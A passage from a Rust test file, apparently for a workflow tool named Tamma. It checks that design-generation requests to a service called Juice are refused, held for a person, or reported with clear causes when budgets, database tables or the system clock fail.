            "command_id": "cmd-orc-accept",
            "response": "accept",
        }),
        "orc:resident",
    );
    assert_eq!(f.fake.count("create_generation"), 0);
    assert!(f.h.events_of("DESIGN.APPROVAL.ALLOWED").is_empty());
}

/// R8-5 support: `count` 0 is refused before anything is reserved, so a reserved row always has
/// at least one design and `designs.max(1)` in `settle_design_spend` never changes anything.
#[test]
fn r8_a_count_of_zero_is_refused_so_a_spend_always_has_a_design() {
    let f = fx();
    f.set_budget(json!(5));
    let (caller, access) = designer(None);
    let r = f.wf.design_tool_call(
        &caller,
        &access,
        CREATE,
        json!({"prompt": "A pricing page", "count": 0}),
    );
    assert!(r.is_err(), "{r:?}");
    assert_eq!(spend_outcomes(&f), vec![]);
}

/// R8 probe (passes): one bad pending row is skipped and the count says how many were settled.
#[test]
fn r8_recovery_counts_only_the_rows_it_settled() {
    let f = fx();
    f.set_budget(json!(5));
    for (id, usd, at) in [
        ("s-bad", -5_i64, "2026-11-01T00:00:00Z"),
        ("s-good-1", 40_000, "2026-11-02T00:00:00Z"),
        ("s-good-2", 40_000, "2026-11-03T00:00:00Z"),
    ] {
        f.db()
            .execute(
                "INSERT INTO design_spend (spend_id, project_id, period, designs, usd_micros, source, answered_by, decision_id, outcome, at)
                 VALUES (?1, ?2, '2026-11', 1, ?3, 'estimated', 'budget', ?1, 'pending', ?4)",
                rusqlite::params![id, PROJECT, usd, at],
            )
            .unwrap();
    }
    assert_eq!(f.wf.recover().unwrap()["design_spends_settled"], 2);
    assert_eq!(f.spent().len(), 2);
    // The bad row stays pending; a second start settles nothing more.
    assert_eq!(f.wf.recover().unwrap()["design_spends_settled"], 0);
}

/// R8 probe (passes): the start-up settle cannot read the pending rows (the table is gone), and
/// recovery still goes on: `design_spends_settled` is 0 and the rest of `recover` runs. Before
/// this test no test of the PR ran that arm of `recover` (`service.rs`, "settling pending Juice
/// spends failed").
#[test]
fn r8_recovery_goes_on_when_the_pending_spends_cannot_be_read() {
    let f = fx();
    f.db().execute("DROP TABLE design_spend", []).unwrap();
    let report = f.wf.recover().unwrap();
    assert_eq!(report["design_spends_settled"], 0, "{report}");
    assert!(report.get("orc").is_some(), "{report}");
}

// ---------------------------------------------------------------------------------------------
// R9.
// ---------------------------------------------------------------------------------------------

fn price_rows(f: &Fx) -> i64 {
    f.db()
        .query_row("SELECT COUNT(*) FROM design_price", [], |r| r.get(0))
        .unwrap()
}

/// Stores a per-action "off" for Juice creates the way an older Tamma saved it. Per-action levels
/// were removed, so it is ignored: it neither refuses nor allows anything.
fn save_legacy_create_off(f: &Fx) {
    f.policy(|p| {
        p.action_assignments
            .push(tamma_workflows::governance::ActionAssignment {
                action_key: "design.generation.create".into(),
                min_autonomy: None,
                enabled: Some(false),
            });
    });
}

/// A create from an agent whose role may not use Juice: refused before anything else.
fn try_other_role(f: &Fx, count: u64) -> std::result::Result<Value, String> {
    let (caller, mut access) = designer(None);
    access.role_allowed = false;
    f.wf.design_tool_call(
        &caller,
        &access,
        CREATE,
        json!({"prompt": "A pricing page", "count": count}),
    )
    .map_err(|e| e.to_string())
}

/// R9-P2: a create that is refused never reaches Juice and leaves nothing on record. Today the
/// create reads the Juice account first (a call to Juice), and writes the price it names. (A
/// saved per-action "off" is ignored, so the refusal here is the role's.)
#[test]
fn r9_a_denied_create_makes_no_juice_call_and_writes_nothing() {
    let f = fx();
    f.set_budget(json!(5));
    save_legacy_create_off(&f);
    let before = (f.fake.count("get_account"), price_rows(&f));
    let out = try_other_role(&f, 1).unwrap();
    assert_eq!(out["status"], "denied", "{out}");
    assert_eq!(f.fake.count("create_generation"), 0);
    assert_eq!(
        (f.fake.count("get_account"), price_rows(&f)),
        before,
        "a denied create called Juice and wrote a price"
    );
    // The saved "off" did not refuse the designer: its create is decided by the rules (a
    // budget is set, so it is not refused) and never denied.
    assert_ne!(f.design(1)["status"], "denied");
}

/// R9-P3: the clock is outside the calendar. A person-confirmed create reads no budget
/// records; its reserve cannot work out the month. The answer says the database refused the
/// write, which is not what happened.
#[test]
fn r9_a_clock_outside_the_calendar_is_not_blamed_on_the_database() {
    let f = fx();
    f.h.clock.set(400_000_000_000_000);
    let out = try_confirmed(&f, 1);
    let said = format!("{out:?}");
    assert_eq!(f.fake.count("create_generation"), 0, "{said}");
    assert!(!said.contains("database refused"), "{said}");
}

/// R9-P4: DESIGN-BUDGET.md: a create whose records cannot be put on record "for any reason (an
/// unreadable price, a missing table, a locked database)" is not sent and answers `needs_you`
/// with `reason: "budget_unreadable"`, on every path. A designer's create with the budget table
/// gone is not sent, but it answers an SQL error, not that answer.
#[test]
fn r9_a_missing_budget_table_stops_a_designers_create_with_a_needs_you_answer() {
    let f = fx();
    f.db().execute("DROP TABLE design_budgets", []).unwrap();
    let out = try_design(&f, 1);
    assert_eq!(f.fake.count("create_generation"), 0);
    let out = out.unwrap_or_else(|e| panic!("an SQL error, not a needs_you answer: {e}"));
    held(&out);
    assert_eq!(out["reason"], "budget_unreadable", "{out}");
}

/// R9-P4b: the same, when the database refuses the price the account names (read before the
/// budget is asked): the create is not sent, and the designer gets an SQL error instead of the
/// `needs_you` answer DESIGN-BUDGET.md gives "for any reason (... a locked database)".
#[test]
fn r9_a_price_the_database_refuses_stops_a_designers_create_with_a_needs_you_answer() {
    let f = fx();
    f.set_budget(json!(5));
    f.db()
        .execute_batch(
            "CREATE TRIGGER refuse_price BEFORE INSERT ON design_price
             BEGIN SELECT RAISE(ABORT, 'database is locked'); END;",
        )
        .unwrap();
    let out = try_design(&f, 1);
    assert_eq!(f.fake.count("create_generation"), 0);
    let out = out.unwrap_or_else(|e| panic!("an SQL error, not a needs_you answer: {e}"));
    held(&out);
    assert_eq!(out["reason"], "budget_unreadable", "{out}");
}

/// What an answer for a create that never ran must not carry.
fn claims_the_budget_ran_it(out: &Value) -> Option<String> {
    (out.get("approved_by").is_some() || out["budget"].get("state").is_some()).then(|| {
        format!(
            "approved_by = {}, budget = {}",
            out["approved_by"], out["budget"]
        )
    })
}

/// R9-P1 (passing): every path where a create is not sent answers without `approved_by` or the
/// budget's `state`, sends nothing to Juice and counts no spend.
#[test]
fn r9_no_unsent_create_carries_approved_by_the_state_or_a_spend() {
    let mut bad = Vec::new();
    let mut check = |path: &str, f: &Fx, out: Result<Value, String>| {
        let Ok(out) = out else { return };
        // A held create (used up, unpriced, none) shows the budget state as its reason, but is
        // never `approved_by`; a create stopped after the budget answered shows neither.
        let held_for_the_person = ["used up", "unpriced", "no budget"].contains(&path);
        if out.get("approved_by").is_some()
            || (!held_for_the_person && out["budget"].get("state").is_some())
        {
            bad.push(format!(
                "{path}: {}",
                claims_the_budget_ran_it(&out).unwrap_or_default()
            ));
        }
        let counted: i64 = f
            .db()
            .query_row(
                "SELECT COUNT(*) FROM design_spend WHERE outcome <> 'not_charged'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        if f.fake.count("create_generation") != 0 || counted != 0 || !f.spent().is_empty() {
            bad.push(format!("{path}: sent or counted"));
        }
    };
    // Budget answers, no Juice on this computer.
    {
        let h = Harness::new();
        let wf = h.open();
        let f = without_juice(h, wf);
        f.h.clock.set(LATE_NOVEMBER);
        dial(&f.wf, 75);
        f.set_budget(json!(5));
        f.db()
            .execute("INSERT INTO design_price (id, per_design_micros, source, at) VALUES (1, 40000, 'account', 'x')", [])
            .unwrap();
        let out = try_design(&f, 1);
        check("no juice, budget", &f, out);
        let out = try_confirmed(&f, 1);
        check("no juice, confirmed", &f, out);
    }
    // Budget answers, the spend row is refused.
    {
        let f = fx();
        f.set_budget(json!(5));
        f.db()
            .execute_batch("CREATE TRIGGER t BEFORE INSERT ON design_spend BEGIN SELECT RAISE(ABORT,'database is locked'); END;")
            .unwrap();
        let out = try_design(&f, 1);
        check("reserve refused", &f, out);
        let out = try_confirmed(&f, 1);
        check("reserve refused, confirmed", &f, out);
    }
    // Stored price unreadable, person-confirmed.
    {
        let f = fx();
        f.fake.set_account_money(false, false);
        f.db()
            .execute("INSERT INTO design_price (id, per_design_micros, source, at) VALUES (1, 0, 'account', 'x')", [])
            .unwrap();
        let out = try_confirmed(&f, 1);
        check("unreadable price, confirmed", &f, out);
    }
    // Used up, unpriced, none, count refused.
    {
        let f = fx();
        f.set_budget(json!(0.01));
        let out = try_design(&f, 1);
        check("used up", &f, out);
        let f = fx();
        f.fake.set_account_money(true, false);
        f.set_budget(json!(5));
        let out = try_design(&f, 1);
        check("unpriced", &f, out);
        let f = fx();
        let out = try_design(&f, 1);
        check("no budget", &f, out);
        let out = try_design(&f, 9);
        assert!(out.is_err(), "count 9 is refused");
    }
    assert!(bad.is_empty(), "{bad:?}");
}

/// R9-P5 (passing): an escalation accept whose card names no Juice create runs nothing, even
/// when a held create exists for the workflow. Each strip is its own test: each starts a git
/// project and a design step (about six seconds alone, mostly git and fsync), so one test with
/// four of them took four times as long and, on a busy machine, longer than the rest together.
fn accept_without_a_juice_card_runs_no_held_design(strip: &str) {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let workflow_id = run["workflow_id"].as_str().unwrap().to_owned();
    let card = pending_task(&f.wf, &workflow_id);
    let changed = f
        .db()
        .execute(
            &format!("UPDATE bookmarks SET request = {strip} WHERE workflow_id = ?1 AND closed_at IS NULL"),
            [&workflow_id],
        )
        .unwrap();
    assert!(changed >= 1, "{strip}");
    f.h.agent.push_body(K::UxSpec, design_brief());
    let _ = f.wf.task_respond(
        json!({
            "task_id": card["task_id"],
            "expected_revision": card["revision"],
            "command_id": "cmd-r9",
            "response": "accept",
        }),
        "local:test",
    );
    assert_eq!(f.fake.count("create_generation"), 0, "{strip}");
    assert!(
        f.h.events_of("DESIGN.APPROVAL.ALLOWED").is_empty(),
        "{strip}"
    );
}

#[test]
fn r9_accept_with_the_design_budget_card_removed_runs_no_held_design() {
    accept_without_a_juice_card_runs_no_held_design(
        "json_remove(request, '$.evidence.designBudget')",
    );
}

#[test]
fn r9_accept_with_the_design_budget_card_a_string_runs_no_held_design() {
    accept_without_a_juice_card_runs_no_held_design(
        "json_set(request, '$.evidence.designBudget', 'x')",
    );
}

#[test]
fn r9_accept_with_the_design_budget_card_empty_runs_no_held_design() {
    accept_without_a_juice_card_runs_no_held_design(
        "json_set(request, '$.evidence.designBudget', json('{}'))",
    );
}

#[test]
fn r9_accept_with_the_card_naming_no_ask_runs_no_held_design() {
    accept_without_a_juice_card_runs_no_held_design(
        "json_remove(request, '$.evidence.designBudget.decision_id')",
    );
}

// Round 9: every failure before a create is sent answers with its own cause.

/// The person allows a held create on its card, and then the database refuses the price the
/// Juice account names (read before the reserve). Nothing is sent; the designer is told the
/// write failed, not handed an error.
#[test]
fn allow_whose_named_price_the_database_refuses_sends_nothing_and_says_so() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let card = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    f.db()
        .execute_batch(
            "CREATE TRIGGER refuse_price BEFORE INSERT ON design_price
             BEGIN SELECT RAISE(ABORT, 'database is locked'); END;",
        )
        .unwrap();
    f.h.agent.push_body(K::UxSpec, design_brief());
    respond(&f.wf, &card, "accept", json!({}));
    assert_eq!(f.fake.count("create_generation"), 0);
    assert!(
        design_prompts(&f.h)
            .iter()
            .any(|p| p.contains("its database refused the write")
                && p.contains("tell the person: Check that Tamma can write to its database.")),
        "the designer was not told the write failed"
    );
}

/// Allow, and then the price table cannot be read at all while the account names no price:
/// the reserve's read fails. Nothing is sent; the designer is told the read failed.
#[test]
fn allow_whose_price_cannot_be_read_sends_nothing_and_says_so() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let card = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    f.fake.set_account_money(false, false);
    f.db().execute("DROP TABLE design_price", []).unwrap();
    f.h.agent.push_body(K::UxSpec, design_brief());
    let _ = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        respond(&f.wf, &card, "accept", json!({}))
    }));
    assert_eq!(f.fake.count("create_generation"), 0);
    assert!(
        design_prompts(&f.h)
            .iter()
            .any(|p| p.contains("its database refused the read")
                && p.contains("tell the person: Check that Tamma can read its database.")),
        "the designer was not told the read failed"
    );
}

/// A designer's create when the budget table cannot be read: the answer names a failed read,
/// not a stored value Tamma never writes, and not a failed write.
#[test]
fn a_budget_table_that_cannot_be_read_is_named_as_a_failed_read() {
    let f = fx();
    f.db().execute("DROP TABLE design_budgets", []).unwrap();
    let out = try_design(&f, 1).unwrap();
    assert_eq!(f.fake.count("create_generation"), 0);
    assert_eq!(out["reason"], "budget_unreadable", "{out}");
    let said = out["message"].as_str().unwrap_or_default();
    assert!(said.contains("its database refused the read"), "{out}");
}

/// The clock is outside the calendar. A designer's create (which reads the month's budget)
/// and a person-confirmed one (whose reserve needs the month) both answer with the clock as the
/// cause; nothing is sent.
#[test]
fn a_clock_outside_the_calendar_is_named_on_both_paths() {
    for confirmed in [false, true] {
        let f = fx();
        f.set_budget(json!(5));
        f.h.clock.set(400_000_000_000_000);
        let out = if confirmed {
            try_confirmed(&f, 1)
        } else {
            try_design(&f, 1)
        }
        .unwrap_or_else(|e| panic!("confirmed {confirmed}: an error, not an answer: {e}"));
        assert_eq!(f.fake.count("create_generation"), 0);
        assert_eq!(out["reason"], "budget_unreadable", "{out}");
        assert!(
            out["message"]
                .as_str()
                .unwrap_or_default()
                .contains("this computer's clock reads a time outside the calendar"),
            "confirmed {confirmed}: {out}"
        );
    }
}

/// Allow when the clock has left the calendar: the designer is told to check the date and
/// time, and nothing is sent.
#[test]
fn allow_when_the_clock_is_outside_the_calendar_names_the_clock() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let card = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    f.h.agent.push_body(K::UxSpec, design_brief());
    f.h.clock.set(400_000_000_000_000);
    let _ = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        respond(&f.wf, &card, "accept", json!({}))
    }));
    assert_eq!(f.fake.count("create_generation"), 0);
    assert!(
        design_prompts(&f.h).iter().any(|p| p
            .contains("this computer's clock reads a time outside the calendar")
            && p.contains("tell the person: Check this computer's date and time.")),
        "the designer was not told to check the clock"
    );
}

// ---------------------------------------------------------------------------------------------
// R10 pins.
// ---------------------------------------------------------------------------------------------

/// R10-pin 1: refusal comes first. With every budget table gone and the price table refusing
/// writes, a create from a role that may not use Juice still answers `denied` (it reads and
/// writes none of them). A saved per-action "off" is ignored, and it makes no designer's or
/// person's create denied either: with the tables gone, nothing is sent.
#[test]
fn r10_a_denied_create_does_not_touch_any_budget_table() {
    let f = fx();
    save_legacy_create_off(&f);
    f.db()
        .execute_batch(
            "DROP TABLE design_budgets; DROP TABLE design_spend; DROP TABLE design_price;",
        )
        .unwrap();
    let accounts = f.fake.count("get_account");
    let out = try_other_role(&f, 1).unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(out["status"], "denied", "{out}");
    assert!(out.get("approved_by").is_none(), "{out}");
    assert_eq!(f.fake.count("get_account"), accounts);
    for confirmed in [false, true] {
        let out = if confirmed {
            try_confirmed(&f, 1)
        } else {
            try_design(&f, 1)
        };
        if let Ok(out) = out {
            assert_ne!(out["status"], "denied", "confirmed {confirmed}: {out}");
            assert_ne!(out["status"], "completed", "confirmed {confirmed}: {out}");
        }
    }
    assert_eq!(f.fake.count("create_generation"), 0);
}

/// R10-pin 2: no create's decision is made after its first Juice call: a create the rules
/// escalate for the person (no budget) records one decision, and the account read that follows
/// it leaves no create sent.
#[test]
fn r10_a_held_create_records_one_rules_decision_and_sends_nothing() {
    let f = fx();
    let out = try_design(&f, 1).unwrap();
    held(&out);
    assert_eq!(f.fake.count("create_generation"), 0);
    let decisions = f.h.events_of("DECISION.AUDIT.MADE");
    assert_eq!(
        decisions
            .iter()
            .filter(|d| d["decider"] == "rules" && d["actionId"] == "design.generation.create")
            .count(),
        1,
        "{decisions:?}"
    );
}

/// R10-pin 3: Allow with the price table gone and the clock outside the calendar both answer
/// without failing the workflow, so the `catch_unwind` those tests wrap `respond` in hides
/// nothing today.
#[test]
fn r10_allow_with_a_missing_price_table_does_not_fail_the_workflow() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let card = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    f.fake.set_account_money(false, false);
    f.db().execute("DROP TABLE design_price", []).unwrap();
    f.h.agent.push_body(K::UxSpec, design_brief());
    let after = respond(&f.wf, &card, "accept", json!({}));
    assert_eq!(f.fake.count("create_generation"), 0);
    let run = status(&f.wf, after["workflow"]["workflow_id"].as_str().unwrap());
    assert_ne!(run["status"], "failed", "{run}");
}

// ---------------------------------------------------------------------------------------------
// R10.
// ---------------------------------------------------------------------------------------------

/// What the answer to a create that was not sent must say: the cause, in the card's words.
fn names_the_write_the_database_refused(out: &Value) -> bool {
    out["message"]
        .as_str()
        .unwrap_or_default()
        .contains("its database refused the write")
}

/// R10-P1: the decision's own record is a write before the send. A database that refuses it
/// ends a create in a raw error ("internal workflow store error"), not the `needs_you` answer
/// DESIGN-BUDGET.md gives "every failure before the send", on both paths.
#[test]
fn r10_a_decision_the_database_cannot_record_stops_a_create_with_a_needs_you_answer() {
    for confirmed in [false, true] {
        let f = fx();
        f.set_budget(json!(5));
        f.db()
            .execute_batch(
                "CREATE TRIGGER refuse_audit BEFORE INSERT ON outbox
                 WHEN NEW.event_type = 'DECISION.AUDIT.MADE'
                 BEGIN SELECT RAISE(ABORT, 'database is locked'); END;",
            )
            .unwrap();
        let out = if confirmed {
            try_confirmed(&f, 1)
        } else {
            try_design(&f, 1)
        };
        assert_eq!(
            f.fake.count("create_generation"),
            0,
            "confirmed {confirmed}"
        );
        let out =
            out.unwrap_or_else(|e| panic!("confirmed {confirmed}: an error, not an answer: {e}"));
        held(&out);
        assert_eq!(out["reason"], "budget_unreadable", "{out}");
        assert!(names_the_write_the_database_refused(&out), "{out}");
    }
}

/// R10-P2: the policy the decision is made from cannot be read (a missing table, a locked
/// database). The create is not sent, and the answer is the read-refused one, not an error.
#[test]
fn r10_a_policy_the_database_cannot_read_stops_a_create_with_a_needs_you_answer() {
    let f = fx();
    f.set_budget(json!(5));
    f.db().execute("DROP TABLE policy", []).unwrap();
    let out = try_design(&f, 1);
    assert_eq!(f.fake.count("create_generation"), 0);
    let out = out.unwrap_or_else(|e| panic!("an error, not an answer: {e}"));
    held(&out);
    assert_eq!(out["reason"], "budget_unreadable", "{out}");
    assert!(
        out["message"]
            .as_str()
            .unwrap_or_default()
            .contains("its database refused the read"),
        "{out}"
    );
}

/// R10-P3: a design step's create that the budget holds for the person is written to
/// `design_held` before the card is made. A database that refuses that write ends the call in
/// a raw error, with no card that names the cause.
#[test]
fn r10_a_held_create_the_database_cannot_keep_answers_with_the_write_cause() {
    let (h, repo) = Harness::new().with_git();
    ui_project(&repo);
    let f = fx_on(h);
    let (workflow_id, _approval) = run_at_design(&f, &repo);
    f.db()
        .execute_batch(
            "CREATE TRIGGER refuse_hold BEFORE INSERT ON design_held
             BEGIN SELECT RAISE(ABORT, 'database is locked'); END;",
        )
        .unwrap();
    let (caller, access) = designer(Some(&workflow_id));
    let out = f.wf.design_tool_call(
        &caller,
        &access,
        CREATE,
        serde_json::from_str(STEP_ARGS).unwrap(),
    );
    assert_eq!(f.fake.count("create_generation"), 0);
    let out = out.unwrap_or_else(|e| panic!("an error, not an answer: {e}"));
    assert_eq!(out["status"], "needs_you", "{out}");
    assert!(names_the_write_the_database_refused(&out), "{out}");
}

/// R10-P4: Allow, and the database refuses to take the held create off its row. Today the
/// error fails the whole workflow and the designer is told nothing; every other failure before
/// the send tells the designer, in the card's words, and the step goes on.
#[test]
fn r10_allow_whose_held_create_cannot_be_taken_tells_the_designer_the_write_failed() {
    let (f, out, run) = design_step(None, 0);
    held(&out);
    let card = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    f.db()
        .execute_batch(
            "CREATE TRIGGER refuse_take BEFORE DELETE ON design_held
             BEGIN SELECT RAISE(ABORT, 'database is locked'); END;",
        )
        .unwrap();
    f.h.agent.push_body(K::UxSpec, design_brief());
    let _ = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        respond(&f.wf, &card, "accept", json!({}))
    }));
    assert_eq!(f.fake.count("create_generation"), 0);
    assert!(
        design_prompts(&f.h)
            .iter()
            .any(|p| p.contains("its database refused the write")
                && p.contains("tell the person: Check that Tamma can write to its database.")),
        "the designer was not told the write failed"
    );
}

/// R10-P5: Allow with no Juice on this computer. The held create is taken (and gone), then the
/// tool event cannot be written, and the error fails the workflow: the designer is never told
/// that nothing was sent, though the create is already consumed.
#[test]
fn r10_allow_with_no_juice_and_an_event_the_database_refuses_still_tells_the_designer() {
    let (h, repo) = Harness::new().with_git();
    ui_project(&repo);
    let wf = h.open();
    let f = without_juice(h, wf);
    f.h.clock.set(LATE_NOVEMBER);
    let (f, out, run) = design_step_on(f, &repo, None, 0, serde_json::from_str(STEP_ARGS).unwrap());
    held(&out);
    let card = pending_task(&f.wf, run["workflow_id"].as_str().unwrap());
    f.db()
        .execute_batch(
            "CREATE TRIGGER refuse_event BEFORE INSERT ON outbox
             WHEN NEW.event_type = 'ORC.BUILTIN_TOOL.COMPLETED'
             BEGIN SELECT RAISE(ABORT, 'database is locked'); END;",
        )
        .unwrap();
    f.h.agent.push_body(K::UxSpec, design_brief());
    let _ = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        respond(&f.wf, &card, "accept", json!({}))
    }));
    assert!(
        design_prompts(&f.h)
            .iter()
            .any(|p| p.contains("Tamma sent nothing to Juice")
                && p.contains("Check that Tamma can write to its database")),
        "the designer was not told the write failed and nothing was sent"
    );
    // The take and the refused event are one transaction: the create is still held.
    let kept: i64 = f
        .db()
        .query_row("SELECT COUNT(*) FROM design_held", [], |r| r.get(0))
        .unwrap();
    assert_eq!(kept, 1, "the allowed create was taken without its event");
}

/// R10-P6: the answer, the design step's card and the Allow path use the same wording, and the
/// card and Allow name what the person can do. The answer a designer (or the person's own
/// create) gets names the cause but not the action.
#[test]
fn r10_the_answer_to_an_unsent_create_names_the_action_as_the_card_does() {
    let remedy_unreadable = "Fix or remove the budget records";
    let remedy_unread = "Check that Tamma can read its database";
    let remedy_unwritten = "Check that Tamma can write to its database";
    let remedy_clock = "Check this computer's date and time";
    let mut missing = Vec::new();
    let mut check = |cause: &str, remedy: &str, out: std::result::Result<Value, String>| {
        let out = out.unwrap_or_else(|e| panic!("{cause}: an error, not an answer: {e}"));
        if !out.to_string().contains(remedy) {
            missing.push(format!("{cause}: {out}"));
        }
    };
    // A stored value Tamma never writes.
    let f = fx();
    f.set_budget(json!(5));
    f.db()
        .execute("UPDATE design_budgets SET limit_micros = -1", [])
        .unwrap();
    check("unreadable", remedy_unreadable, try_design(&f, 1));
    // The database refused the read.
    let f = fx();
    f.db().execute("DROP TABLE design_budgets", []).unwrap();
    check("unread", remedy_unread, try_design(&f, 1));
    // The database refused the write.
    let f = fx();
    f.db()
        .execute_batch(
            "CREATE TRIGGER t BEFORE INSERT ON design_spend
             BEGIN SELECT RAISE(ABORT, 'database is locked'); END;",
        )
        .unwrap();
    check("unwritten", remedy_unwritten, try_confirmed(&f, 1));
    // The clock is outside the calendar.
    let f = fx();
    f.h.clock.set(400_000_000_000_000);
    check("clock", remedy_clock, try_confirmed(&f, 1));
    assert!(
        missing.is_empty(),
        "the answer names no action: {missing:#?}"
    );
}
